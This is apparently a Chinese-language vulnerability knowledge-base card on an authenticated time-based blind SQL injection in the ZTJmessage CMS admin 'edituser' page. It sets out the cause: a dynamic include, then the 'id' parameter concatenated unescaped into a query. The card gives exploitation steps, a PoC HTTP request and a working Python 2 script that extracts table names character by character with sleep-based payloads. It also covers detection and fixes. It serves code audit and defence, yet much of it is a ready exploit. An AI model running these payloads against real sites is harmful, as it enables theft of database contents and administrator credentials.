---
id: web-generic-sqli-ztjmessage-admin-edituser-id-time-blind
title: ZTJmessage CMS 后台 edituser 菜单 id 时间盲注：location 动态包含 edituser.Menu.php 后 sel 直拼 WHERE id
type: scenario
domain: web
path: web/generic/sqli
technique: ztjmessage-admin-edituser-id-time-blind
aliases:
- ZTJmessage SQL 注入
- edituser.Menu.php 注入
- location 动态包含注入
- 后台管理员编辑 id 注入
tags:
- php
- sqli
- time-based-blind
- admin
- cms
- code-audit
- ztjmessage
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V829
  verified_at: '2026-11-15T21:14:16+08:00'
  notes: 已对照原文与44张截图核对：admin/index.php 的 location 动态包含 edituser.Menu.php（图13/14）、edituser id 未过滤直拼 sel('adminuser',WHERE id='$UserId')、sel 拼接 mysql_query（图15）均与原文一致；原文时间盲注脚本与 -1' or if(...sleep(1.5)...)--+ 载荷一致，脚本以 admin 会话运行，属后台注入，confidence medium 合理。已修正一处表述：AdminControl 在 admin/index.php 实例化而非 common.php（common.php 实例化 AdminLogin/UserRequest，图1/10）。dedup 与前台 reply 卡为同 CMS 不同入口/sink，其余候选非同链。原文未声明版本，未设 affected_versions。未验证点：未复现时间盲注延迟。
---

## 一句话结论

ZTJmessage CMS 后台入口 `admin/index.php` 按 `location` 参数动态包含 `<location>.Menu.php`，`edituser.Menu.php` 把 `$_GET['id']` 原样拼进 `sel('adminuser',"WHERE \`id\` = '$UserId'")`，`sel` 再直接拼接执行，未做任何转义；登录后台后即可用 `-1' or if(...,sleep(1.5),0)--+` 做时间盲注拖库。

## 原理

- **动态包含**：`admin/index.php` 先 `require_once '../common.php'`（`common.php` 中实例化 `AdminLogin`、`UserRequest`；`admin/index.php` 随后实例化 `AdminControl`），再取 `$Location=$_GET['location']`；当 `$Location` 非空时调用 `$AdminControl->Menu($Location)` 返回菜单名，并检查 `SITE_DIR.'admin/'.$AdminMenu.'.Menu.php'` 存在后 `require_once` 包含。传 `location=edituser` 即包含 `admin/edituser.Menu.php`。
- **注入点**：`edituser.Menu.php` 中 `$UserId = $_GET['id'];` 后直接 `$DataBase->sel('adminuser', "WHERE \`id\` = '$UserId'");`，没有 `intval`、`addslashes`、`check_zzs` 之类的过滤。
- **sink**：`MysqlLib` 的 `sel($tablename,$condition)` 在 condition 非空时拼成 `SELECT * FROM \`表名\` $condition` 并 `mysql_query` 执行，字符串直接进入 SQL。
- **为什么能盲注**：`id` 位于单引号字符串内，`-1' or ...` 可闭合；语句后半段用 `--+` 注释。页面不回显查询结果，但 `if(条件,sleep(1.5),0)` 会让响应延迟，可按时间判断真假逐字符取数。
- **权限前提**：该菜单属于后台管理员功能，需已登录且拥有 edituser 菜单权限（文章以 admin 高权限账号测试）；属于后台 SQL 注入，可读取全库（管理员表、配置等）。

## 触发条件

- 目标为 ZTJmessage CMS，`admin/index.php` 的 `location` 动态包含逻辑可用。
- 攻击者已取得后台会话（任意拥有用户管理/编辑用户菜单权限的账号）。
- 数据库为 MySQL，PHP 使用 `mysql_query` 直拼；未部署拦截 `if/sleep/substr` 等关键词的 WAF。

## 利用步骤

1. 登录后台，访问 `admin/index.php?location=edituser`，确认页面加载出「编辑管理员」表单并带 `id` 参数。
2. 把 `id` 改为 `1'` 观察是否报错/异常；再用 `1' and sleep(3)--+` 确认时间延迟。
3. 用二分法脚本逐字符提取：先 `database()`，再 `information_schema.tables`、目标表字段，最后管理员账号口令。
4. 读取到管理员口令后尝试破解或直接利用其它后台功能（文件管理/模板等）进一步拿权限。

## PoC

```http
GET /ZTJmessage/admin/index.php?location=edituser&id=1'%20and%20sleep(3)--+ HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>
```

时间盲注脚本（原文形态，Python 2）：

```python
import requests, time
url = "http://127.0.0.1/ZTJmessage/admin/index.php?location=edituser&id="
header = {"Cookie": "PHPSESSID=<后台会话>"}
i, flag = 0, ''
while True:
    i += 1
    head, tail = 32, 128
    while head < tail:
        mid = (head + tail) / 2
        payload = "-1' or if(ascii(substr((select group_concat(table_name) from "
        payload += "information_schema.tables where table_schema=database()),{0},1))>{1},sleep(1.5),0)--+"
        payload = payload.format(i, mid)
        t = time.time()
        requests.get(url + payload, headers=header)
        if time.time() - t > 2:
            head = mid + 1
        else:
            tail = mid
    if head != 32:
        flag += chr(head); print(flag)
    else:
        break
```

## 变体与关联

- 变体：同一后台还有 `siteinfo`、`editsuer`、`dbmanage` 等 location 对应不同 `.Menu.php`/`.Action.php`，可继续审计其中的 `$_GET/$_POST` 拼接点。
- 变体：`sel` 的 condition 由调用方拼接，任何调用方漏过滤都会形成注入；可全局搜索 `->sel(` 回溯参数。
- 关联：[[web-generic-sqli-ztjmessage-reply-content-update-time-blind]]（同一 CMS 前台留言回复的 UPDATE 注入，入口与 sink 不同）。

## 检测与防御

- 修复：`id` 强制 `intval`；`sel` 改为参数化/预处理，禁止调用方拼接 condition。
- 输入过滤统一：后台所有入口使用白名单/类型转换，不要依赖分散的 if 判断。
- 检测：`location=edituser` 请求的 `id` 出现单引号、`or`、`if(`、`sleep(`、`substr(`；后台短时间大量带延迟的请求。
- 权限：后台账号最小权限、强口令与二次认证；数据库账号只授予业务所需权限。
